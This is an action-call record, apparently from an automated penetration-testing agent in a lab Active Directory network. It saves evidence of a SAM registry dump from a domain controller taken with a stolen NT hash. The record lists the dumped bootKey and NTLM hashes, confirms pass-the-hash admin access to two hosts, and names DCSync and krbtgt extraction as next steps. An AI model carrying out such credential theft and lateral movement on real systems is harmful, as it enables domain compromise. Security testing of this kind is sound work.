# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"WINTERFELL DC（192.168.56.11）注册表 SAM 导出（bash + impacket RemoteOperations，使用 robb.stark NT 哈希建立管理员 SMB 会话）：\n- 目标系统 bootKey：82ee58af282f7f45a0884477f1b4c952\n- SAM 哈希输出：Administrator:500:aad3b435b51404eeaad3b435b51404ee:dbd13e1c4e338284ac4e9874f7de6ef4:::；Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::；DefaultAccount:503 同空哈希\n- 该 Administrator:500 哈希随后经 PtH 验证：Pwn3d! NORTH/Administrator -\u003e 192.168.56.11 (C$ admin) 与 Pwn3d! NORTH/Administrator -\u003e 192.168.56.22 (C$ admin)\n含义：从 robb.stark（DC 本地管理员）升级到域管理员账户哈希状态，DC 与成员服务器 .22 完全可控，为 DCSync/krbtgt 提取提供权限基础。","identifier":"escalation_admin_hash_attempt6","tool_name":"bash"}
```

